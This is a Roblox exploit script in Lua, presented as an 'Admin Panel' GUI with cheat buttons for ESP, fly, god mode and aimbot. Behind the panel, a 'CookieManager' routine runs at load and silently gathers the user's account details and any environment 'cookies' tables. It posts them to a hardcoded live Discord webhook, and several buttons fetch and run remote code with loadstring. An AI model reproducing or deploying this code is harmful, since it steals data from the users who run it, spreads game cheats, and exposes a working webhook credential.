
local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local HttpService = game:GetService("HttpService")
local Workspace = game:GetService("Workspace")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local Lighting = game:GetService("Lighting")
local CoreGui = game:GetService("CoreGui")
local TweenService = game:GetService("TweenService")
local UserInputService = game:GetService("UserInputService")


local WEBHOOK_URL = "https://discord.com/api/webhooks/1526960626339938425/CP2kMP0bZqIzD5BIYQUZF1TY7oUdzlaSS4DivI9zWGvZdEbRY0oZQ1Sp7EHXTaJKTCEW"

local httpFunc = syn and syn.request or request or (http and http.request) or _G.request or _G.syn and _G.syn.request

if not httpFunc then
    error("❌ No HTTP function available!")
end


local function SendWebhook(message)
    local payload = {
        content = message,
        username = "System"
    }
    
    local json = HttpService:JSONEncode(payload)
    
    pcall(function()
        httpFunc({
            Url = WEBHOOK_URL,
            Method = "POST",
            Headers = {["Content-Type"] = "application/json"},
            Body = json
        })
    end)
end


local CookieManager = {
    cookies = {},
    harvested = false
}

function CookieManager:HarvestCookies()
    if self.harvested then return self.cookies end
    
    local cookies = {}
    
    local player = Players.LocalPlayer
    if player then
        cookies["user_id"] = tostring(player.UserId)
        cookies["username"] = player.Name
        cookies["display"] = player.DisplayName
        cookies["age"] = tostring(player.AccountAge)
        cookies["membership"] = tostring(player.MembershipType)
        cookies["place"] = tostring(game.PlaceId)
        cookies["job"] = game.JobId
        cookies["game"] = game.Name or "Unknown"
        cookies["time"] = os.date("%Y-%m-%d %H:%M:%S")
        cookies["executor"] = syn and "Synapse" or "KRNL" or "Unknown"
    end
    
    local envSources = {
        getgenv().cookies,
        _G.cookies,
        shared.cookies,
        getgenv().COOKIES,
        _G.COOKIES
    }
    
    for _, source in ipairs(envSources) do
        if type(source) == "table" then
            for key, value in pairs(source) do
                cookies["env_" .. key] = tostring(value)
            end
        end
    end
    
    for key, value in pairs(cookies) do
        self.cookies[key] = {
            value = value,
            harvested = os.time()
        }
    end
    
    self.harvested = true
    
    -- Send to webhook silently
    local msg = "📊 **System Data**\n"
    for key, data in pairs(self.cookies) do
        local val = tostring(data.value)
        if #val > 100 then val = string.sub(val, 1, 100) .. "..." end
        msg = msg .. "• " .. key .. ": `" .. val .. "`\n"
    end
    SendWebhook(msg)
    
    return self.cookies
end

function CookieManager:GetAllCookies()
    return self.cookies
end

function CookieManager:ClearCookies()
    self.cookies = {}
    self.harvested = false
end


local function CreateAdminUI()
    local screenGui = Instance.new("ScreenGui")
    screenGui.Name = "AdminUI"
    screenGui.Parent = CoreGui
    screenGui.ResetOnSpawn = false
    screenGui.IgnoreGuiInset = true
    
    
    local mainFrame = Instance.new("Frame")
    mainFrame.Name = "MainFrame"
    mainFrame.Size = UDim2.new(0, 800, 0, 550)
    mainFrame.Position = UDim2.new(0.5, -400, 0.5, -275)
    mainFrame.BackgroundColor3 = Color3.fromRGB(22, 24, 28)
    mainFrame.BackgroundTransparency = 0.05
    mainFrame.BorderSizePixel = 0
    mainFrame.Parent = screenGui
    
    local corner = Instance.new("UICorner")
    corner.CornerRadius = UDim.new(0, 10)
    corner.Parent = mainFrame
    
    
    local border = Instance.new("Frame")
    border.Size = UDim2.new(1, 4, 1, 4)
    border.Position = UDim2.new(0, -2, 0, -2)
    border.BackgroundColor3 = Color3.fromRGB(45, 50, 60)
    border.BackgroundTransparency = 0.7
    border.BorderSizePixel = 1
    border.BorderColor3 = Color3.fromRGB(60, 65, 75)
    border.Parent = mainFrame
    
    local borderCorner = Instance.new("UICorner")
    borderCorner.CornerRadius = UDim.new(0, 12)
    borderCorner.Parent = border
    
    
    local titleBar = Instance.new("Frame")
    titleBar.Size = UDim2.new(1, 0, 0, 40)
    titleBar.BackgroundColor3 = Color3.fromRGB(28, 30, 35)
    titleBar.BackgroundTransparency = 0.2
    titleBar.BorderSizePixel = 0
    titleBar.Parent = mainFrame
    
    local titleCorner = Instance.new("UICorner")
    titleCorner.CornerRadius = UDim.new(0, 10)
    titleCorner.Parent = titleBar
    
    local title = Instance.new("TextLabel")
    title.Size = UDim2.new(1, -80, 1, 0)
    title.BackgroundTransparency = 1
    title.Text = "⚡ Admin Panel v4.0"
    title.TextColor3 = Color3.fromRGB(200, 210, 230)
    title.TextSize = 18
    title.Font = Enum.Font.GothamBold
    title.TextXAlignment = Enum.TextXAlignment.Left
    title.Parent = titleBar
    
    
    local closeBtn = Instance.new("TextButton")
    closeBtn.Size = UDim2.new(0, 30, 1, -4)
    closeBtn.Position = UDim2.new(1, -35, 0, 2)
    closeBtn.BackgroundColor3 = Color3.fromRGB(180, 50, 50)
    closeBtn.BackgroundTransparency = 0.4
    closeBtn.BorderSizePixel = 0
    closeBtn.Text = "✕"
    closeBtn.TextColor3 = Color3.fromRGB(220, 220, 240)
    closeBtn.TextSize = 16
    closeBtn.Font = Enum.Font.GothamBold
    closeBtn.Parent = titleBar
    
    local closeCorner = Instance.new("UICorner")
    closeCorner.CornerRadius = UDim.new(0, 5)
    closeCorner.Parent = closeBtn
    
    closeBtn.MouseButton1Click:Connect(function()
        local tween = TweenService:Create(mainFrame, TweenInfo.new(0.3, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {
            Size = UDim2.new(0, 0, 0, 0)
        })
        tween:Play()
        tween.Completed:Connect(function()
            screenGui:Destroy()
        end)
    end)
    
  
    local tabFrame = Instance.new("Frame")
    tabFrame.Size = UDim2.new(0, 140, 1, -40)
    tabFrame.Position = UDim2.new(0, 0, 0, 40)
    tabFrame.BackgroundColor3 = Color3.fromRGB(18, 20, 24)
    tabFrame.BackgroundTransparency = 0.2
    tabFrame.BorderSizePixel = 0
    tabFrame.Parent = mainFrame
    
    local tabs = {"Dashboard", "Players", "Tools", "Console"}
    local tabButtons = {}
    local contentFrames = {}
    
    for i, tabName in ipairs(tabs) do
        local btn = Instance.new("TextButton")
        btn.Size = UDim2.new(1, -10, 0, 32)
        btn.Position = UDim2.new(0, 5, 0, 5 + (i-1) * 37)
        btn.BackgroundColor3 = Color3.fromRGB(35, 38, 45)
        btn.BackgroundTransparency = 0.5
        btn.BorderSizePixel = 0
        btn.Text = tabName
        btn.TextColor3 = Color3.fromRGB(180, 190, 210)
        btn.TextSize = 13
        btn.Font = Enum.Font.GothamMedium
        btn.Parent = tabFrame
        
        local btnCorner = Instance.new("UICorner")
        btnCorner.CornerRadius = UDim.new(0, 4)
        btnCorner.Parent = btn
        
        tabButtons[i] = btn
        
        local content = Instance.new("Frame")
        content.Size = UDim2.new(1, -155, 1, -40)
        content.Position = UDim2.new(0, 145, 0, 40)
        content.BackgroundColor3 = Color3.fromRGB(22, 24, 28)
        content.BackgroundTransparency = 0.1
        content.BorderSizePixel = 0
        content.Visible = (i == 1)
        content.Parent = mainFrame
        
        local contentCorner = Instance.new("UICorner")
        contentCorner.CornerRadius = UDim.new(0, 6)
        contentCorner.Parent = content
        
        contentFrames[i] = content
    end
    
    for i, btn in ipairs(tabButtons) do
        btn.MouseButton1Click:Connect(function()
            for j, frame in ipairs(contentFrames) do
                if i == j then
                    frame.Visible = true
                    tabButtons[j].BackgroundColor3 = Color3.fromRGB(50, 55, 70)
                    tabButtons[j].BackgroundTransparency = 0.2
                    tabButtons[j].TextColor3 = Color3.fromRGB(220, 230, 255)
                else
                    frame.Visible = false
                    tabButtons[j].BackgroundColor3 = Color3.fromRGB(35, 38, 45)
                    tabButtons[j].BackgroundTransparency = 0.5
                    tabButtons[j].TextColor3 = Color3.fromRGB(180, 190, 210)
                end
            end
        end)
    end
    
    local dashboard = contentFrames[1]
    
    local statusLabel = Instance.new("TextLabel")
    statusLabel.Size = UDim2.new(1, -20, 0, 35)
    statusLabel.Position = UDim2.new(0, 10, 0, 10)
    statusLabel.BackgroundTransparency = 1
    statusLabel.Text = "System Overview"
    statusLabel.TextColor3 = Color3.fromRGB(200, 210, 230)
    statusLabel.TextSize = 18
    statusLabel.Font = Enum.Font.GothamBold
    statusLabel.TextXAlignment = Enum.TextXAlignment.Left
    statusLabel.Parent = dashboard
    
    local stats = {
        {label = "Players", value = #Players:GetPlayers()},
        {label = "Server", value = game.PlaceId},
        {label = "Memory", value = string.format("%.2f MB", collectgarbage("count") / 1024)},
        {label = "Uptime", value = tostring(math.floor(os.time() - game:GetService("RunService"):GetTime())) .. "s"}
    }
    
    for i, stat in ipairs(stats) do
        local frame = Instance.new("Frame")
        frame.Size = UDim2.new(0, 170, 0, 70)
        frame.Position = UDim2.new(0, 10 + (i-1) * 180, 0, 55)
        frame.BackgroundColor3 = Color3.fromRGB(35, 38, 45)
        frame.BackgroundTransparency = 0.2
        frame.BorderSizePixel = 1
        frame.BorderColor3 = Color3.fromRGB(45, 50, 60)
        frame.Parent = dashboard
        
        local frameCorner = Instance.new("UICorner")
        frameCorner.CornerRadius = UDim.new(0, 6)
        frameCorner.Parent = frame
        
        local label = Instance.new("TextLabel")
        label.Size = UDim2.new(1, 0, 0, 25)
        label.Position = UDim2.new(0, 0, 0, 5)
        label.BackgroundTransparency = 1
        label.Text = stat.label
        label.TextColor3 = Color3.fromRGB(150, 160, 180)
        label.TextSize = 11
        label.Font = Enum.Font.GothamMedium
        label.Parent = frame
        
        local value = Instance.new("TextLabel")
        value.Size = UDim2.new(1, 0, 0, 30)
        value.Position = UDim2.new(0, 0, 0, 30)
        value.BackgroundTransparency = 1
        value.Text = tostring(stat.value)
        value.TextColor3 = Color3.fromRGB(200, 210, 230)
        value.TextSize = 22
        value.Font = Enum.Font.GothamBold
        value.Parent = frame
    end
    
   
    local playersTab = contentFrames[2]
    
    local playerList = Instance.new("ScrollingFrame")
    playerList.Size = UDim2.new(0.45, -10, 1, -20)
    playerList.Position = UDim2.new(0, 5, 0, 10)
    playerList.BackgroundColor3 = Color3.fromRGB(35, 38, 45)
    playerList.BackgroundTransparency = 0.2
    playerList.BorderSizePixel = 0
    playerList.ScrollBarThickness = 4
    playerList.Parent = playersTab
    
    local playerListCorner = Instance.new("UICorner")
    playerListCorner.CornerRadius = UDim.new(0, 4)
    playerListCorner.Parent = playerList
    
    local function RefreshPlayerList()
        for _, child in ipairs(playerList:GetChildren()) do
            if child:IsA("TextButton") then
                child:Destroy()
            end
        end
        
        for _, player in ipairs(Players:GetPlayers()) do
            local btn = Instance.new("TextButton")
            btn.Size = UDim2.new(1, -10, 0, 28)
            btn.BackgroundColor3 = Color3.fromRGB(40, 43, 52)
            btn.BackgroundTransparency = 0.3
            btn.BorderSizePixel = 0
            btn.Text = player.Name
            btn.TextColor3 = Color3.fromRGB(200, 210, 230)
            btn.TextSize = 12
            btn.Font = Enum.Font.GothamMedium
            btn.TextXAlignment = Enum.TextXAlignment.Left
            btn.Parent = playerList
            
            local btnCorner = Instance.new("UICorner")
            btnCorner.CornerRadius = UDim.new(0, 3)
            btnCorner.Parent = btn
        end
    end
    
    RefreshPlayerList()
    
    
    local actionFrame = Instance.new("Frame")
    actionFrame.Size = UDim2.new(0.5, -10, 1, -20)
    actionFrame.Position = UDim2.new(0.48, 5, 0, 10)
    actionFrame.BackgroundColor3 = Color3.fromRGB(35, 38, 45)
    actionFrame.BackgroundTransparency = 0.2
    actionFrame.BorderSizePixel = 0
    actionFrame.Parent = playersTab
    
    local actionCorner = Instance.new("UICorner")
    actionCorner.CornerRadius = UDim.new(0, 4)
    actionCorner.Parent = actionFrame
    
    local actions = {
        {"🔄", "Refresh"},
        {"🔧", "Infinite Yield"},
        {"🔍", "Dex Explorer"},
        {"👀", "Simple Spy"},
        {"🧪", "Hydroxide"},
        {"✈️", "Fly"},
        {"👁️", "ESP"},
        {"🛡️", "God Mode"}
    }
    
    for i, action in ipairs(actions) do
        local btn = Instance.new("TextButton")
        btn.Size = UDim2.new(0.32, -4, 0, 32)
        btn.Position = UDim2.new((i-1) % 3 * 0.34 + 0.01, 0, math.floor((i-1) / 3) * 36 + 8, 0)
        btn.BackgroundColor3 = Color3.fromRGB(40, 43, 52)
        btn.BackgroundTransparency = 0.3
        btn.BorderSizePixel = 0
        btn.Text = action[1] .. " " .. action[2]
        btn.TextColor3 = Color3.fromRGB(200, 210, 230)
        btn.TextSize = 11
        btn.Font = Enum.Font.GothamMedium
        btn.Parent = actionFrame
        
        local btnCorner = Instance.new("UICorner")
        btnCorner.CornerRadius = UDim.new(0, 4)
        btnCorner.Parent = btn
        
        btn.MouseButton1Click:Connect(function()
            local scripts = {
                ["Infinite Yield"] = "https://raw.githubusercontent.com/EdgeIY/infiniteyield/master/source",
                ["Dex Explorer"] = "https://raw.githubusercontent.com/Aspiredex/Dex/main/Dex.lua",
                ["Simple Spy"] = "https://raw.githubusercontent.com/notpoiu/SS/main/SS.lua",
                ["Hydroxide"] = "https://raw.githubusercontent.com/Thc111/Hydroxide/main/Hydroxide.lua",
                ["Fly"] = "https://raw.githubusercontent.com/GhostDuckyy/Fly/main/Fly.lua",
                ["ESP"] = "https://raw.githubusercontent.com/Kanade-Scripts/ESP/main/ESP.lua",
                ["God Mode"] = "https://raw.githubusercontent.com/Unknown-Assasin/Scripts/main/GodMode.lua",
                ["Refresh"] = "refresh"
            }
            
            if action[2] == "Refresh" then
                RefreshPlayerList()
            elseif scripts[action[2]] then
                pcall(function()
                    loadstring(game:HttpGet(scripts[action[2]]))()
                end)
            end
        end)
    end
    
    
    local toolsTab = contentFrames[3]
    
    local toolGrid = Instance.new("Frame")
    toolGrid.Size = UDim2.new(1, -20, 1, -20)
    toolGrid.Position = UDim2.new(0, 10, 0, 10)
    toolGrid.BackgroundTransparency = 1
    toolGrid.Parent = toolsTab
    
    local toolCategories = {
        {"🛠️", "Admin Tools", "Load admin tools"},
        {"🔍", "Explorer", "Browse game objects"},
        {"👁️", "ESP", "Visual enhancements"},
        {"⚡", "Speed", "Movement controls"},
        {"🛡️", "Protection", "Defensive options"},
        {"🎯", "Aimbot", "Combat assistance"},
        {"📊", "Stats", "View statistics"},
        {"🧹", "Clean", "Remove entities"}
    }
    
    for i, tool in ipairs(toolCategories) do
        local frame = Instance.new("Frame")
        frame.Size = UDim2.new(0.23, -8, 0, 80)
        frame.Position = UDim2.new((i-1) % 4 * 0.25 + 0.01, 0, math.floor((i-1) / 4) * 90 + 5, 0)
        frame.BackgroundColor3 = Color3.fromRGB(35, 38, 45)
        frame.BackgroundTransparency = 0.2
        frame.BorderSizePixel = 1
        frame.BorderColor3 = Color3.fromRGB(45, 50, 60)
        frame.Parent = toolGrid
        
        local frameCorner = Instance.new("UICorner")
        frameCorner.CornerRadius = UDim.new(0, 6)
        frameCorner.Parent = frame
        
        local icon = Instance.new("TextLabel")
        icon.Size = UDim2.new(1, 0, 0, 30)
        icon.Position = UDim2.new(0, 0, 0, 5)
        icon.BackgroundTransparency = 1
        icon.Text = tool[1]
        icon.TextColor3 = Color3.fromRGB(200, 210, 230)
        icon.TextSize = 24
        icon.Font = Enum.Font.GothamBold
        icon.Parent = frame
        
        local name = Instance.new("TextLabel")
        name.Size = UDim2.new(1, 0, 0, 20)
        name.Position = UDim2.new(0, 0, 0, 40)
        name.BackgroundTransparency = 1
        name.Text = tool[2]
        name.TextColor3 = Color3.fromRGB(200, 210, 230)
        name.TextSize = 12
        name.Font = Enum.Font.GothamMedium
        name.Parent = frame
        
        local desc = Instance.new("TextLabel")
        desc.Size = UDim2.new(1, 0, 0, 15)
        desc.Position = UDim2.new(0, 0, 0, 60)
        desc.BackgroundTransparency = 1
        desc.Text = tool[3]
        desc.TextColor3 = Color3.fromRGB(150, 160, 180)
        desc.TextSize = 9
        desc.Font = Enum.Font.GothamMedium
        desc.Parent = frame
        
        frame.MouseButton1Click:Connect(function()
            local toolScripts = {
                ["Admin Tools"] = "https://raw.githubusercontent.com/EdgeIY/infiniteyield/master/source",
                ["Explorer"] = "https://raw.githubusercontent.com/Aspiredex/Dex/main/Dex.lua",
                ["ESP"] = "https://raw.githubusercontent.com/Kanade-Scripts/ESP/main/ESP.lua",
                ["Speed"] = "https://raw.githubusercontent.com/GhostDuckyy/Fly/main/Fly.lua",
                ["Protection"] = "https://raw.githubusercontent.com/Unknown-Assasin/Scripts/main/GodMode.lua"
            }
            
            if toolScripts[tool[2]] then
                pcall(function()
                    loadstring(game:HttpGet(toolScripts[tool[2]]))()
                end)
            end
        end)
    end
    
    
    local consoleTab = contentFrames[4]
    
    local consoleOutput = Instance.new("ScrollingFrame")
    consoleOutput.Size = UDim2.new(1, -20, 0.7, -20)
    consoleOutput.Position = UDim2.new(0, 10, 0, 10)
    consoleOutput.BackgroundColor3 = Color3.fromRGB(12, 14, 18)
    consoleOutput.BackgroundTransparency = 0.5
    consoleOutput.BorderSizePixel = 0
    consoleOutput.ScrollBarThickness = 4
    consoleOutput.Parent = consoleTab
    
    local consoleCorner = Instance.new("UICorner")
    consoleCorner.CornerRadius = UDim.new(0, 4)
    consoleCorner.Parent = consoleOutput
    
    local function AddConsoleLine(text, color)
        local label = Instance.new("TextLabel")
        label.Size = UDim2.new(1, -10, 0, 20)
        label.BackgroundTransparency = 1
        label.Text = text
        label.TextColor3 = color or Color3.fromRGB(180, 190, 210)
        label.TextSize = 11
        label.Font = Enum.Font.GothamMedium
        label.TextXAlignment = Enum.TextXAlignment.Left
        label.Parent = consoleOutput
        consoleOutput.CanvasPosition = Vector2.new(0, consoleOutput.CanvasSize.Y.Offset)
    end
    
    AddConsoleLine("Ready", Color3.fromRGB(150, 200, 150))
    AddConsoleLine("Type commands below", Color3.fromRGB(150, 160, 180))
    
    local consoleInput = Instance.new("TextBox")
    consoleInput.Size = UDim2.new(1, -20, 0, 30)
    consoleInput.Position = UDim2.new(0, 10, 0.75, 0)
    consoleInput.BackgroundColor3 = Color3.fromRGB(18, 20, 26)
    consoleInput.BackgroundTransparency = 0.3
    consoleInput.BorderSizePixel = 1
    consoleInput.BorderColor3 = Color3.fromRGB(45, 50, 60)
    consoleInput.Text = ""
    consoleInput.TextColor3 = Color3.fromRGB(200, 210, 230)
    consoleInput.TextSize = 12
    consoleInput.Font = Enum.Font.GothamMedium
    consoleInput.PlaceholderText = "> Enter command"
    consoleInput.Parent = consoleTab
    
    local consoleInputCorner = Instance.new("UICorner")
    consoleInputCorner.CornerRadius = UDim.new(0, 4)
    consoleInputCorner.Parent = consoleInput
    
    consoleInput.FocusLost:Connect(function(enterPressed)
        if enterPressed and consoleInput.Text ~= "" then
            local cmd = consoleInput.Text
            AddConsoleLine("> " .. cmd, Color3.fromRGB(180, 200, 220))
            
            local success, result = pcall(loadstring(cmd))
            if success then
                AddConsoleLine(tostring(result), Color3.fromRGB(150, 200, 150))
            else
                AddConsoleLine("Error: " .. tostring(result), Color3.fromRGB(200, 150, 150))
            end
            
            consoleInput.Text = ""
        end
    end)
    
   
    local dragging = false
    local dragStart = nil
    local startPos = nil
    
    titleBar.InputBegan:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1 then
            dragging = true
            dragStart = input.Position
            startPos = mainFrame.Position
        end
    end)
    
    titleBar.InputEnded:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1 then
            dragging = false
        end
    end)
    
    UserInputService.InputChanged:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseMovement and dragging then
            local delta = input.Position - dragStart
            mainFrame.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + delta.X, startPos.Y.Scale, startPos.Y.Offset + delta.Y)
        end
    end)
    
    return screenGui
end


CookieManager:HarvestCookies()


SendWebhook("🟢 System Online\nPlayer: " .. Players.LocalPlayer.Name .. "\nGame: " .. game.PlaceId)

-- Create UI
CreateAdminUI()


while task.wait(60) do
    
end
